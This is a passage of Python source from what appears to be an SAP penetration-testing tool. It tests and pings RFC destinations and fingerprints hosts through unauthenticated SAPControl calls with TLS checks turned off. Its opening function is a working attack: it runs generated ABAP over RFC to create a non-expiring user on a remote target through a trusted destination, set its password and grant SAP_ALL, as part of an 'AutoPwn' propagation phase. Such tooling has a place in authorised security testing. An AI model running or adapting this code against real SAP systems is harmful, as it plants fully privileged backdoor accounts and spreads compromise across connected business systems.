    system.  The BAPIs execute on the TARGET system through the RFC
    connection.

    Returns dict with: success, message, username
    """
    result = {"success": False, "message": "", "username": username}

    # Keep all ABAP lines under 72 chars (PROGRAM table LINE width)
    # Use short variable names: d=destination
    d = destination
    u = username
    p = password

    abap_lines = [
        "REPORT zsapm.",
        "DATA: rv TYPE TABLE OF bapiret2,",
        "      rs LIKE LINE OF rv,",
        "      rt TYPE TABLE OF bapiret2,",
        "      pw TYPE bapipwd,",
        "      px TYPE bapipwdx,",
        "      lo TYPE bapilogond,",
        "      ad TYPE bapiaddr3,",
        "      pt TYPE TABLE OF bapiprof,",
        "      ps TYPE bapiprof.",
        f"pw-bapipwd = '{p}'.",
        "lo-ustyp = 'S'.",
        "lo-gltgb = '99991231'.",
        "ad-firstname = 'SAPMAP'.",
        "ad-lastname = 'Security'.",
        "CALL FUNCTION 'BAPI_USER_CREATE1'",
        f"  DESTINATION '{d}'",
        "  EXPORTING",
        f"    username  = '{u}'",
        "    password  = pw",
        "    logondata = lo",
        "    address   = ad",
        "  TABLES",
        "    return    = rv.",
        "LOOP AT rv INTO rs.",
        "  IF rs-type CA 'EA'.",
        "    WRITE: / 'ERR:', rs-message.",
        "  ELSE.",
        "    WRITE: / 'USER_CREATED'.",
        # Set productive password via BAPI_USER_CHANGE
        # (CREATE1 only sets initial pwd requiring change)
        "    CLEAR rv.",
        f"    px-bapipwd = '{p}'.",
        "    CALL FUNCTION 'BAPI_USER_CHANGE'",
        f"      DESTINATION '{d}'",
        "      EXPORTING",
        f"        username  = '{u}'",
        "        password  = pw",
        "        passwordx = px.",
        "    ps-bapiprof = 'SAP_ALL'.",
        "    APPEND ps TO pt.",
        "    ps-bapiprof = 'SAP_NEW'.",
        "    APPEND ps TO pt.",
        "    CALL FUNCTION",
        "      'BAPI_USER_PROFILES_ASSIGN'",
        f"      DESTINATION '{d}'",
        "      EXPORTING",
        f"        username = '{u}'",
        "      TABLES",
        "        profiles = pt",
        "        return   = rt.",
        "    WRITE: / 'SAP_ALL_OK'.",
        "  ENDIF.",
        "ENDLOOP.",
    ]

    import time as _time
    t_start = _time.time()
    src_desc = "?"
    if creds is not None:
        src_desc = f"{creds.username}@{creds.client or '?'} " \
                   f"(inst={creds.instance_nr or '?'})"

    print(f"[*] {node.sid}: create_user_via_destination — START")
    print(f"    source sid:      {node.sid}")
    print(f"    source host:     {node.ip or node.hostname or '?'}")
    print(f"    caller creds:    {src_desc}")
    print(f"    RFC destination: {d}  "
          f"(BAPIs execute on remote target via this SM59 entry)")
    print(f"    new username:    {u}")
    print(f"    new password:    {'*' * min(len(p or ''), 12)} "
          f"({len(p or '')} chars)")
    print(f"    ABAP program:    ZSAPM  ({len(abap_lines)} lines, "
          f"{sum(len(l) for l in abap_lines)} chars)")
    print(f"    ABAP report will call:")
    print(f"      1. BAPI_USER_CREATE1        DESTINATION {d!r}")
    print(f"      2. BAPI_USER_CHANGE         DESTINATION {d!r}"
          f"  (sets productive password — clears initial-pwd flag)")
    print(f"      3. BAPI_USER_PROFILES_ASSIGN DESTINATION {d!r}"
          f"  (assigns SAP_ALL + SAP_NEW)")

    try:
        with _get_connection(node, creds) as conn:
            print(f"[+] {node.sid}: RFC connection opened to source "
                  f"({_time.time() - t_start:.2f}s)")
            print(f"[*] {node.sid}: submitting ABAP via "
                  f"RFC_ABAP_INSTALL_AND_RUN (may fall back to "
                  f"/SAPDS/RFC_ABAP_INSTALL_RUN if the first is not "
                  f"granted)")
            t_run = _time.time()
            run = _run_abap_program(conn, abap_lines, "ZSAPM")
            print(f"    [i] {node.sid}: ABAP submission returned in "
                  f"{_time.time() - t_run:.2f}s (fm={run.get('fm_name')!r})")

            if not run["success"]:
                result["message"] = run["error"]
                print(f"[-] {node.sid}: ABAP run FAILED — {run['error']}")
                print(f"[*] {node.sid}: create_user_via_destination — "
                      f"END (ABAP-FAIL, "
                      f"{round(_time.time() - t_start, 2)}s)")
                return result

            output = run["output"]
            print(f"[*] {node.sid}: FM used: {run['fm_name']} — "
                  f"{len(output)} WRITE line(s):")
            for line in output:
                print(f"    ABAP → {line}")

            if any("USER_CREATED" in l for l in output):
                result["success"] = True
                if any("SAP_ALL_OK" in l for l in output):
                    result["message"] = (f"User {u} created with "
                                         f"SAP_ALL via DESTINATION")
                    print(f"[+] {node.sid}: User {u} created AND "
                          f"SAP_ALL assigned on remote target via "
                          f"DESTINATION {d}")
                else:
                    result["message"] = (f"User {u} created via "
                                         f"DESTINATION (SAP_ALL uncertain)")
                    print(f"[+] {node.sid}: User {u} created on remote "
                          f"target via {d} — SAP_ALL uncertain (no "
                          f"'SAP_ALL_OK' marker in ABAP output; check "
                          f"WRITEs above)")
            else:
                err = [l for l in output if "ERR:" in l]
                if err:
                    result["message"] = err[0]
                    print(f"[-] {node.sid}: remote user creation "
                          f"ERROR — {err[0]}")
                else:
                    result["message"] = (f"Unexpected output: "
                                         f"{output}")
                    print(f"[-] {node.sid}: unexpected ABAP output "
                          f"(no USER_CREATED marker, no ERR: line): "
                          f"{output}")

    except Exception as e:
        result["message"] = format_rfc_exception(e)
        logger.error(f"Remote user creation via DESTINATION: {format_rfc_exception(e)}")
        print(f"[-] {node.sid}: create_user_via_destination EXCEPTION: "
              f"{format_rfc_exception(e)}")

    print(f"[*] {node.sid}: create_user_via_destination — END "
          f"(OK={result['success']}, "
          f"{round(_time.time() - t_start, 2)}s)")
    return result


# ---------------------------------------------------------------------------
# Delete user via BAPI
# ---------------------------------------------------------------------------

def delete_user(node: SAPNode, username: str,
                creds: Credentials = None) -> bool:
    """Delete a user via BAPI_USER_DELETE."""
    try:
        with _get_connection(node, creds) as conn:
            result = conn.call(BAPI_USER_DELETE, USERNAME=username)
            ret = result.get("RETURN", {})
            if isinstance(ret, list):
                for entry in ret:
                    if entry.get("TYPE", "") in ("E", "A"):
                        print(f"[-] {node.sid}: Delete failed: {entry.get('MESSAGE', '')}")
                        return False
            elif ret.get("TYPE", "") in ("E", "A"):
                print(f"[-] {node.sid}: Delete failed: {ret.get('MESSAGE', '')}")
                return False
            print(f"[+] User {username} deleted from {node.sid}")
            return True
    except Exception as e:
        logger.error(f"User deletion failed for {username}@{node.sid}: {format_rfc_exception(e)}")
        print(f"[-] {node.sid}: Delete error: {format_rfc_exception(e)}")
        return False


# ---------------------------------------------------------------------------
# RFC connection testing (/SDF/RFC_CHECK with DEST_CHECK_CONNECTION fallback)
# ---------------------------------------------------------------------------

def _test_via_sdf_rfc_check(conn, destination_name: str, result: dict) -> bool:
    """Try /SDF/RFC_CHECK. Returns True if the FM exists, False if not found."""
    try:
        # Bound at 25 s so a broken destination (pointing at a dead
        # gateway or a firewalled host) doesn't hang Test RFCs for
        # 60-120 s per entry.  25 s > typical 20 s ping threshold
        # /SDF/RFC_CHECK applies internally, so real slow-but-working
        # destinations still complete.
        check_result, timed_out = _run_with_timeout(
            conn.call, 25.0,
            RFC_CHECK_FM,
            IV_DESTINATION=destination_name,
            **RFC_CHECK_PARAMS,
        )
        if timed_out:
            _detach_if_timed_out(conn, True)
            result["logon_ok"] = False
            result["ping_ok"] = False
            result["error"] = (f"timeout after 25s on /SDF/RFC_CHECK — "
                                f"destination probably broken")
            logger.debug(f"/SDF/RFC_CHECK on {destination_name} timed out")
            return True  # handled; don't fall back — fallback would also hang

        result["logon_message"] = check_result.get("EV_LOGON_MESSAGE", "").strip()
        result["ping_ok"] = check_result.get("EV_PING_MESSAGE", "").strip() != ""
        result["ping_status"] = str(check_result.get("EV_PING_STATUS", "")).strip()
        logon_status = check_result.get("EV_LOGON_STATUS", "")
        if str(logon_status).strip() == "1":
            result["logon_ok"] = True
        else:
            result["logon_ok"] = RFC_LOGON_SUCCESS_TEXT in result["logon_message"]

        lat_ms = check_result.get("EV_LATENCY_IN_MS", 0)
        if isinstance(lat_ms, int) and lat_ms > 0:
            result["latency_ms"] = lat_ms
        else:
            latency_msg = check_result.get("EV_LATENCY_MESSAGE", "")
            if latency_msg:
                try:
                    import re
                    match = re.search(r'(\d+)', latency_msg)
                    if match:
                        result["latency_ms"] = int(match.group(1))
                except Exception:
                    pass
        return True
    except ABAPApplicationError as e:
        if getattr(e, "key", "") == "FU_NOT_FOUND":
            return False  # FM doesn't exist — caller should use fallback
        raise


def _test_via_dest_check(conn, destination_name: str, result: dict):
    """Fallback: use DEST_CHECK_CONNECTION (available on older NW releases).

    AUTHORIZATION_TEST_RESULT='' means logon OK, 'E' means failed.
    CONNECTION_TEST_RESULT='' means TCP connection OK.
    CONNECTION_PROPERTIES contains remote SID, client, basis release.
    """
    # Bound at 25 s — a broken destination pointing at a dead gateway
    # otherwise hangs the FM inside the source kernel indefinitely.
    # Mirrors the timeout on _test_via_sdf_rfc_check so both probe
    # paths respect the same wall-clock ceiling.
    check_result, timed_out = _run_with_timeout(
        conn.call, 25.0, "DEST_CHECK_CONNECTION", NAME=destination_name)
    if timed_out:
        _detach_if_timed_out(conn, True)
        result["logon_ok"] = False
        result["ping_ok"] = False
        result["error"] = (f"timeout after 25s on DEST_CHECK_CONNECTION "
                            f"— destination probably points at a dead "
                            f"gateway")
        logger.debug(f"DEST_CHECK_CONNECTION on {destination_name} "
                      f"timed out")
        return

    auth_result = check_result.get("AUTHORIZATION_TEST_RESULT", "X").strip()
    conn_result = check_result.get("CONNECTION_TEST_RESULT", "X").strip()
    auth_error = check_result.get("AUTHORIZATION_ERROR_TEXT", "").strip()
    conn_error = check_result.get("CONNECTION_ERROR_TEXT", "").strip()

    result["logon_ok"] = auth_result == ""
    result["ping_ok"] = conn_result == ""
    result["logon_message"] = auth_error or ("RFC Logon successful."
                                             if result["logon_ok"] else "")

    # Extract remote system info from CONNECTION_PROPERTIES
    props = check_result.get("CONNECTION_PROPERTIES", {})
    if isinstance(props, dict):
        result["remote_sid"] = props.get("SYSID", "").strip()
        result["remote_client"] = props.get("CLIENT_USED", "").strip()
        result["remote_release"] = props.get("BASIS_RELEASE", "").strip()


def _test_via_dest_check_raw(conn, destination_name: str, result: dict):
    """Fallback: call DEST_CHECK_CONNECTION via call_raw (bypasses
    RFC_GET_FUNCTION_INTERFACE).  Used when the user has SAP_ALL in
    the database but the authorization buffer hasn't been refreshed yet.
    """
    from sap_rfc_ctypes import RFCTYPE_STRUCTURE, RFC_CHANGING

    # Build DEST_CHECK_CONNECTION function description manually
    # Parameters: NAME (import CHAR 32), AUTHORIZATION_TEST_RESULT (export CHAR 1),
    #             CONNECTION_TEST_RESULT (export CHAR 1), etc.
    props_td = conn._make_type_desc('DEST_CHECK_PROPS', [
        ('SYSID',         RFCTYPE_CHAR, 8,  16),
        ('CLIENT_USED',   RFCTYPE_CHAR, 3,  6),
        ('BASIS_RELEASE', RFCTYPE_CHAR, 4,  8),
        ('HOSTNAME',      RFCTYPE_CHAR, 32, 64),
        ('IPADDR',        RFCTYPE_CHAR, 15, 30),
    ])

    func_desc = conn._make_func_desc('DEST_CHECK_CONNECTION', [
        ('NAME',                       RFC_IMPORT, RFCTYPE_CHAR,      64,  32, None),
        ('AUTHORIZATION_TEST_RESULT',  RFC_EXPORT, RFCTYPE_CHAR,      2,   1,  None),
        ('AUTHORIZATION_ERROR_TEXT',   RFC_EXPORT, RFCTYPE_CHAR,      150, 75, None),
        ('CONNECTION_TEST_RESULT',     RFC_EXPORT, RFCTYPE_CHAR,      2,   1,  None),
        ('CONNECTION_ERROR_TEXT',      RFC_EXPORT, RFCTYPE_CHAR,      150, 75, None),
        ('CONNECTION_PROPERTIES',      RFC_EXPORT, RFCTYPE_STRUCTURE, 0,   0,  props_td),
    ])

    # Same 25 s cap as the metadata-driven fallback — call_raw skips
    # RFC_GET_FUNCTION_INTERFACE but still blocks inside the kernel FM
    # when the destination is dead.
    check_result, timed_out = _run_with_timeout(
        conn.call_raw, 25.0, 'DEST_CHECK_CONNECTION', func_desc,
        NAME=destination_name)
    if timed_out:
        _detach_if_timed_out(conn, True)
        result["logon_ok"] = False
        result["ping_ok"] = False
        result["error"] = (f"timeout after 25s on DEST_CHECK_CONNECTION "
                            f"(raw) — destination probably points at a "
                            f"dead gateway")
        logger.debug(f"DEST_CHECK_CONNECTION raw on {destination_name} "
                      f"timed out")
        return

    auth_result = check_result.get("AUTHORIZATION_TEST_RESULT", "X").strip()
    conn_result = check_result.get("CONNECTION_TEST_RESULT", "X").strip()
    auth_error = check_result.get("AUTHORIZATION_ERROR_TEXT", "").strip()

    result["logon_ok"] = auth_result == ""
    result["ping_ok"] = conn_result == ""
    result["logon_message"] = auth_error or ("RFC Logon successful."
                                             if result["logon_ok"] else "")

    props = check_result.get("CONNECTION_PROPERTIES", {})
    if isinstance(props, dict):
        result["remote_sid"] = props.get("SYSID", "").strip()
        result["remote_client"] = props.get("CLIENT_USED", "").strip()
        result["remote_release"] = props.get("BASIS_RELEASE", "").strip()


TEST_RFC_DESTINATION_OVERALL_TIMEOUT = 60.0
"""Wall-clock ceiling for :func:`test_rfc_destination`.

Fires when every inner per-call timeout has already failed to bound the
work — a defence-in-depth backstop against pyrfc / SDK / connection-open
paths that don't respect Python-level thread abandonment.  60 s comfortably
exceeds the sum of the inner ``/SDF/RFC_CHECK`` (25 s) and
``DEST_CHECK_CONNECTION`` (25 s) caps, so legitimately slow destinations
still complete.  Overrides above this ceiling defeat the safety net —
operators who need longer waits should raise the individual per-call
timeouts, not this one.
"""


def test_rfc_destination(node: SAPNode, destination_name: str,
                         creds: Credentials = None,
                         rfc_check_cache: dict = None,
                         rfc_conn=None) -> dict:
    """Test an RFC destination via /SDF/RFC_CHECK, falling back to
    DEST_CHECK_CONNECTION on older systems where the FM doesn't exist.

    Returns dict with: logon_ok, ping_ok, latency_ms, logon_message, error

    When ``rfc_conn`` (RFCConnection) is supplied and its ``conn_type``
    is 'http', interpret_http_dest_test_result() is invoked afterwards
    to apply SAP Note 1177315's benign-status rule for ADS destinations.
    Callers that already have the RFCConnection handy should pass it in.

    Wall-clock bounded at :data:`TEST_RFC_DESTINATION_OVERALL_TIMEOUT` —
    after that a graceful failure dict is returned regardless of which
    inner call is stuck.  The bulk-retrieve caller (AutoPwn's propagate
    phase, GUI Test RFCs) can then move on to the next destination.
    """
    # Cache lookup and cache-write happen in the wrapper so the impl
    # is a pure function of (node, dest, creds) — safer to abandon
    # to a daemon thread if the timeout fires.
    if rfc_check_cache and destination_name in rfc_check_cache:
        return rfc_check_cache[destination_name]

    result, timed_out = _run_with_timeout(
        _test_rfc_destination_impl,
        TEST_RFC_DESTINATION_OVERALL_TIMEOUT,
        node, destination_name, creds, rfc_conn)

    if timed_out:
        result = {
            "logon_ok": False,
            "ping_ok": False,
            "latency_ms": 0,
            "logon_message": "",
            "error": (f"overall timeout {int(TEST_RFC_DESTINATION_OVERALL_TIMEOUT)}s — "
                       f"destination is unresponsive, skipping"),
        }
        # Print so the operator sees the skip in the AutoPwn log — a
        # silent-return would look identical to a hang from the outside.
        print(f"[-] RFC {destination_name}: watchdog timeout after "
              f"{int(TEST_RFC_DESTINATION_OVERALL_TIMEOUT)}s — skipping "
              f"(destination unresponsive, continuing with next)")
        logger.debug(
            f"test_rfc_destination watchdog fired for "
            f"{destination_name}@{node.sid} after "
            f"{TEST_RFC_DESTINATION_OVERALL_TIMEOUT}s")

    if rfc_check_cache is not None:
        rfc_check_cache[destination_name] = result
    return result


def _test_rfc_destination_impl(node: SAPNode, destination_name: str,
                                creds: Credentials = None,
                                rfc_conn=None) -> dict:
    """Body of :func:`test_rfc_destination` — split out so the public
    entry point can wrap it in an overall watchdog.  Never called
    directly by anything other than the wrapper.
    """
    result = {
        "logon_ok": False,
        "ping_ok": False,
        "latency_ms": 0,
        "logon_message": "",
        "error": "",
    }

    try:
        with _get_connection(node, creds) as conn:
            if not _test_via_sdf_rfc_check(conn, destination_name, result):
                # /SDF/RFC_CHECK not available — fall back
                logger.debug(f"/SDF/RFC_CHECK not found on {node.sid}, "
                             f"using DEST_CHECK_CONNECTION")
                _test_via_dest_check(conn, destination_name, result)

    except Exception as e:
        err_msg = format_rfc_exception(e).split("\n")[0]
        result["error"] = err_msg
        logger.debug(f"RFC check failed for {destination_name}@{node.sid}: {format_rfc_exception(e)}")

        # If the error is due to RFC_GET_FUNCTION_INTERFACE not authorized,
        # try again with call_raw (bypasses the SDK metadata lookup)
        if "RFC_GET_FUNCTION_INTERFACE" in format_rfc_exception(e) or "No RFC authorization" in format_rfc_exception(e):
            try:
                with _get_connection(node, creds) as conn:
                    _test_via_dest_check_raw(conn, destination_name, result)
                    result["error"] = ""  # clear the error on success
            except Exception as e2:
                result["error"] = format_rfc_exception(e2).split("\n")[0]
                logger.debug(f"call_raw DEST_CHECK also failed: {format_rfc_exception(e2)}")

    # Note 1177315 rule for HTTP destinations: reinterpret benign
    # 4xx/5xx statuses as ping_ok=True.  Only fires when the caller
    # passed the RFCConnection so we know the destination type.
    if rfc_conn is not None:
        try:
            interpret_http_dest_test_result(rfc_conn, result)
        except Exception:
            pass

    return result


def ping_rfc_destination(node: SAPNode, destination_name: str,
                         creds: Credentials = None) -> dict:
    """Ping an RFC destination via DEST_CHECK_CONNECTION (primary) which
    also returns the remote SID, falling back to /SDF/RFC_CHECK + separate
    RFC_GET_SYSTEM_INFO if DEST_CHECK_CONNECTION is unavailable.

    Returns dict with: ping_ok, ping_message, remote_sid, remote_hostname,
                       logon_ok, error
    """
    result = {
        "ping_ok": False, "ping_message": "", "logon_ok": False,
        "remote_sid": "", "remote_hostname": "", "remote_ip": "",
        "remote_instance_nr": "", "error": "",
    }

    try:
        with _get_connection(node, creds) as conn:
            # Primary: DEST_CHECK_CONNECTION — returns SID in one call.
            # Bounded at 20 s; a broken SM59 destination otherwise blocks
            # at the TCP layer for 60-120 s and stalls bulk retrieve.
            try:
                check_result, timed_out = _run_with_timeout(
                    conn.call, 20.0,
                    "DEST_CHECK_CONNECTION", NAME=destination_name)
                if timed_out:
                    # Daemon worker is still inside RfcInvoke.  Detach the
                    # handle so the enclosing `with` block's close()
                    # becomes a no-op — otherwise RfcCloseConnection
                    # would itself block waiting for the Invoke to drain.
                    _detach_if_timed_out(conn, True)
                    result["ping_ok"] = False
                    result["error"] = (
                        f"timeout after 20s — destination probably points "
                        f"at a dead gateway")
                    logger.debug(f"DEST_CHECK_CONNECTION on "
                                  f"{destination_name}@{node.sid} timed out")
                    return result
                conn_result = check_result.get(
                    "CONNECTION_TEST_RESULT", "X").strip()
                auth_result = check_result.get(
                    "AUTHORIZATION_TEST_RESULT", "X").strip()
                result["ping_ok"] = conn_result == ""
                result["logon_ok"] = auth_result == ""
                result["ping_message"] = (
                    check_result.get("CONNECTION_ERROR_TEXT", "").strip()
                    or ("OK" if result["ping_ok"] else ""))

                props = check_result.get("CONNECTION_PROPERTIES", {})
                if isinstance(props, dict):
                    result["remote_sid"] = props.get(
                        "SYSID", "").strip()
                    result["remote_hostname"] = props.get(
                        "RFCHOST", "").strip()
                    # CONNECTION_PROPERTIES doesn't carry RFCDEST —
                    # instance_nr comes from RFCSI_EXPORT below (Type-3
                    # RFC only) or from the direct HTTP probe (HTTP).

                # Get IP via RFC_GET_SYSTEM_INFO with DESTINATION
                # (RFCSI_EXPORT contains RFCIPADDR; CONNECTION_PROPERTIES does not).
                # Bound this call too — a destination that passed
                # DEST_CHECK_CONNECTION can still hang on an unrelated
                # second RFC call if the remote side is slow.  15s cap.
                if result["ping_ok"]:
                    try:
                        info, sys_timed_out = _run_with_timeout(
                            conn.call, 15.0,
                            "RFC_GET_SYSTEM_INFO",
                            DESTINATION=destination_name)
                        if sys_timed_out:
                            _detach_if_timed_out(conn, True)
                            logger.debug(f"RFC_GET_SYSTEM_INFO on "
                                          f"{destination_name} timed out "
                                          f"— ping_ok kept, IP skipped")
                            # Don't fall through to the assertions below
                            # that would dereference None
                            raise RuntimeError("sys_info timeout")
                        export = info.get("RFCSI_EXPORT", {})
                        if isinstance(export, dict):
                            result["remote_ip"] = (
                                export.get("RFCIPV6ADDR", "")
                                or export.get("RFCIPADDR", "")
                                or "").strip()
                            if not result["remote_sid"]:
                                result["remote_sid"] = (
                                    export.get("RFCSYSID", "")
                                    or "").strip()
                            if not result["remote_hostname"]:
                                result["remote_hostname"] = (
                                    export.get("RFCHOST", "")
                                    or "").strip()
                            if not result["remote_instance_nr"]:
                                _rd = (export.get("RFCDEST", "")
                                       or "").strip()
                                if _rd:
                                    import re as _re_rd
                                    _mi = _re_rd.search(
                                        r'_(\d{2})$', _rd)
                                    if _mi:
                                        result["remote_instance_nr"] = (
                                            _mi.group(1))
                    except Exception:
                        pass
            except ABAPApplicationError as e:
                if getattr(e, "key", "") == "FU_NOT_FOUND":
                    # DEST_CHECK_CONNECTION not available — fall back to
                    # /SDF/RFC_CHECK for ping + RFC_GET_SYSTEM_INFO for SID
                    logger.debug("DEST_CHECK_CONNECTION not found, "
                                 "falling back to /SDF/RFC_CHECK")
                    try:
                        # 20s cap — same logic as DEST_CHECK_CONNECTION.
                        check_result, fb_timeout = _run_with_timeout(
                            conn.call, 20.0,
                            RFC_CHECK_FM,
                            IV_DESTINATION=destination_name,
                            IV_PING="X")
                        if fb_timeout:
                            _detach_if_timed_out(conn, True)
                            logger.debug(f"/SDF/RFC_CHECK fallback on "
                                          f"{destination_name} timed out")
                            result["error"] = (
                                f"timeout after 20s on /SDF/RFC_CHECK "
                                f"fallback — destination probably broken")
                        else:
                            msg = check_result.get(
                                "EV_PING_MESSAGE", "").strip()
                            status = str(check_result.get(
                                "EV_PING_STATUS", "")).strip()
                            result["ping_message"] = msg
                            result["ping_ok"] = status == "1"
                    except ABAPApplicationError as e2:
                        if getattr(e2, "key", "") != "FU_NOT_FOUND":
                            raise
                    # Get SID separately — also bounded.
                    if result["ping_ok"]:
                        try:
                            info, sys_timeout = _run_with_timeout(
                                conn.call, 15.0,
                                "RFC_GET_SYSTEM_INFO",
                                DESTINATION=destination_name)
                            if sys_timeout:
                                _detach_if_timed_out(conn, True)
                                raise RuntimeError("sys_info timeout")
                            export = info.get("RFCSI_EXPORT", {})
                            if isinstance(export, dict):
                                result["remote_sid"] = (
                                    export.get("RFCSYSID", "")
                                    or "").strip()
                                result["remote_hostname"] = (
                                    export.get("RFCHOST", "")
                                    or "").strip()
                                result["remote_ip"] = (
                                    export.get("RFCIPV6ADDR", "")
                                    or export.get("RFCIPADDR", "")
                                    or "").strip()
                                if not result["remote_instance_nr"]:
                                    _rd2 = (export.get(
                                        "RFCDEST", "") or "").strip()
                                    if _rd2:
                                        import re as _re2
                                        _m2 = _re2.search(
                                            r'_(\d{2})$', _rd2)
                                        if _m2:
                                            result[
                                                "remote_instance_nr"
                                            ] = _m2.group(1)
                        except Exception:
                            pass
                else:
                    raise
    except Exception as e:
        result["error"] = format_rfc_exception(e)

    # Skip cascading fallbacks when our primary timed out — that
    # means the destination's gateway/host IS unreachable (not just
    # the FM is missing).  Running IWB and direct-connect fallbacks
    # just stacks another 60-120 s of TCP retries per destination.
    primary_timed_out = "timeout" in (result.get("error") or "").lower()

    # Fallback: IWB_SHE_RFCDESTINATION_CHECK (available on older kernels
    # where DEST_CHECK_CONNECTION and /SDF/RFC_CHECK don't work)
    if not result["ping_ok"] and result["error"] and not primary_timed_out:
        try:
            result.update(_ping_via_iwb_check(node, destination_name, creds))
        except Exception as e2:
            logger.debug(f"IWB_SHE check also failed: {format_rfc_exception(e2)}")

    # Last-resort fallback: parse RFCDES options and try direct TCP connect
    if not result["ping_ok"] and result["error"] and not primary_timed_out:
        try:
            result.update(_ping_via_direct_connect(node, destination_name, creds))
        except Exception as e2:
            logger.debug(f"Direct connect fallback also failed: {format_rfc_exception(e2)}")

    return result


def _run_sapcontrol_identity_probe(host, port, is_https, result,
                                     timeout, _sock):
    """Populate result["remote_sid"] / "remote_hostname" /
    "remote_instance_nr" via an UNAUTHENTICATED SAPControl
    GetInstanceProperties call.

    Every SAP kernel serves that method with protection=NONE, so no
    credential is needed.  Probes up to three port slots on the same
    host in priority order:
      1. The URL's own port when it matches SAPControl (5NN13/14) or
         Host Agent (1128/1129).
      2. The PARALLEL SAPControl port when the URL is Java HTTP
         (5NN00 → 5NN13/14 on the same instance) or ABAP ICM
         (80NN → 5NN13/14 on inst NN).
      3. Host Agent 1128 as a universal fallback.
    Never overwrites remote_sid when a preceding path (ICF-NF
    error page) already set it.
    """
    if result.get("remote_sid"):
        return
    import re as _re
    _identity_candidates = []
    _port_is_sapcontrol = (
        50000 <= port <= 59999 and port % 100 in (13, 14))
    _port_is_hostagent = port in (1128, 1129)
    _port_is_java_http = (
        50000 <= port <= 59999 and port % 100 in (0, 1))
    _port_is_abap_icm = (
        (8000 <= port <= 8099)
        or (44300 <= port <= 44399))
    if _port_is_sapcontrol:
        _identity_candidates.append((port, is_https,
                                       "/SAPControl.CGI"))
    elif _port_is_hostagent:
        _identity_candidates.append((port, is_https, "/"))
    elif _port_is_java_http:
        _nn = (port - 50000) // 100
        _identity_candidates.append((50013 + _nn * 100, False,
                                       "/SAPControl.CGI"))
        _identity_candidates.append((50014 + _nn * 100, True,
                                       "/SAPControl.CGI"))
    elif _port_is_abap_icm:
        _nn = ((port - 8000) if 8000 <= port <= 8099
               else (port - 44300))
        _identity_candidates.append((50013 + _nn * 100, False,
                                       "/SAPControl.CGI"))
        _identity_candidates.append((50014 + _nn * 100, True,
                                       "/SAPControl.CGI"))
    _identity_candidates.append((1128, False, "/"))

    _sc_body = (
        '<?xml version="1.0" encoding="UTF-8"?>'
        '<SOAP-ENV:Envelope xmlns:SOAP-ENV='
        '"http://schemas.xmlsoap.org/soap/envelope/">'
        '<SOAP-ENV:Body>'
        '<ns1:GetInstanceProperties xmlns:ns1="urn:SAPControl"/>'
        '</SOAP-ENV:Body></SOAP-ENV:Envelope>'
    ).encode("utf-8")

    for _cand_port, _cand_https, _cand_path in _identity_candidates:
        if result.get("remote_sid"):
            return
        try:
            _sc_hdr = (
                f"POST {_cand_path} HTTP/1.0\r\n"
                f"Host: {host}:{_cand_port}\r\n"
                f"Content-Type: text/xml; charset=utf-8\r\n"
                f"Content-Length: {len(_sc_body)}\r\n"
                f"SOAPAction: \"\"\r\n"
                f"User-Agent: sapmap-sapcontrol-ident/1.0\r\n"
                f"Connection: close\r\n\r\n"
            ).encode("iso-8859-1")
            _s3 = _sock.socket(_sock.AF_INET, _sock.SOCK_STREAM)
            _s3.settimeout(min(timeout, 3.0))
            _s3.connect((host, _cand_port))
            if _cand_https:
                import ssl as _ssl
                ctx = _ssl.SSLContext(_ssl.PROTOCOL_TLS_CLIENT)
                ctx.check_hostname = False
                ctx.verify_mode = _ssl.CERT_NONE
                try:
                    ctx.minimum_version = _ssl.TLSVersion.TLSv1
                except (AttributeError, ValueError):
                    pass
                _s3 = ctx.wrap_socket(_s3, server_hostname=host)
            _s3.sendall(_sc_hdr + _sc_body)
            _sc_resp = b""
            try:
                while len(_sc_resp) < 65536:
                    chunk = _s3.recv(4096)
                    if not chunk:
                        break
                    _sc_resp += chunk
            except _sock.timeout:
                pass
            try:
                _s3.close()
            except Exception:
                pass
            _props = {}
            for _item in _re.findall(
                    rb'<item>(.*?)</item>', _sc_resp, _re.DOTALL):
                _mp = _re.search(
                    rb'<(?:[A-Za-z0-9_]+:)?property[^>]*>'
                    rb'([^<]*)</(?:[A-Za-z0-9_]+:)?property>',
                    _item, _re.I)
                _mv = _re.search(
                    rb'<(?:[A-Za-z0-9_]+:)?value[^>]*>'
                    rb'([^<]*)</(?:[A-Za-z0-9_]+:)?value>',
                    _item, _re.I)
                if _mp and _mv:
                    _k = _mp.group(1).decode(
                        "iso-8859-1", "replace").strip().upper()
                    _v = _mv.group(1).decode(
                        "iso-8859-1", "replace").strip()
                    if _k:
                        _props[_k] = _v
            _sc_sid = (_props.get("SAPSYSTEMNAME") or "").strip()
            if len(_sc_sid) == 3 and _sc_sid.isalnum():
                result["remote_sid"] = _sc_sid
                _sc_host = (_props.get("SAPLOCALHOST")
                             or _props.get("INSTANCE_NAME")
                             or "").strip()
                if _sc_host:
                    result["remote_hostname"] = (
                        result["remote_hostname"] or _sc_host)
                _sc_inst = (_props.get("SAPSYSTEM") or "").strip()
                if _sc_inst.isdigit():
                    result["remote_instance_nr"] = _sc_inst.zfill(2)
        except Exception:
            continue


def http_dest_ping(rfc_conn, timeout: float = 5.0) -> dict:
    """Ping a Type-G / Type-H HTTP RFC destination directly.

    The generic ``ping_rfc_destination`` path routes through
    DEST_CHECK_CONNECTION → /SDF/RFC_CHECK → IWB_SHE_RFCDESTINATION_CHECK
    → last-resort direct-TCP-on-33NN.  That last fallback is wrong for
    HTTP destinations: it treats the RFCOPTIONS ``S=`` value as an
    instance number and TCP-connects to ``3300 + int(S)`` — but for
    Type-G/H, ``S=`` is the HTTP port.  Result: a Type-G to
    10.10.1.38:50313 gets probed at 10.10.1.38:3300 and reports
    "not reachable" even when the ICM answers instantly.

    This helper takes the RFCConnection directly, parses conn.http_url,
    does a TCP+HTTP probe against the correct host:port, applies the
    Note 1177315 rule for benign 4xx/5xx statuses, and returns the
    same shape as ``ping_rfc_destination`` so the caller loop can
    swap it in transparently.

    Returns:
      { ping_ok, ping_message, remote_sid, remote_hostname,
        remote_ip, remote_instance_nr, logon_ok, error }
    """
    import socket as _sock
    from urllib.parse import urlparse
    result = {
        "ping_ok": False, "ping_message": "", "logon_ok": False,
        "remote_sid": "", "remote_hostname": "", "remote_ip": "",
        "remote_instance_nr": "", "error": "",
    }
    url = (rfc_conn.http_url or "").strip()
    if not url:
        result["error"] = "no http_url on destination"
        return result
    try:
        parts = urlparse(url)
    except Exception as e:
        result["error"] = f"invalid http_url: {e}"
        return result
    host = parts.hostname or ""
    if not host:
        result["error"] = "http_url has no hostname"
        return result
    scheme = (parts.scheme or "http").lower()
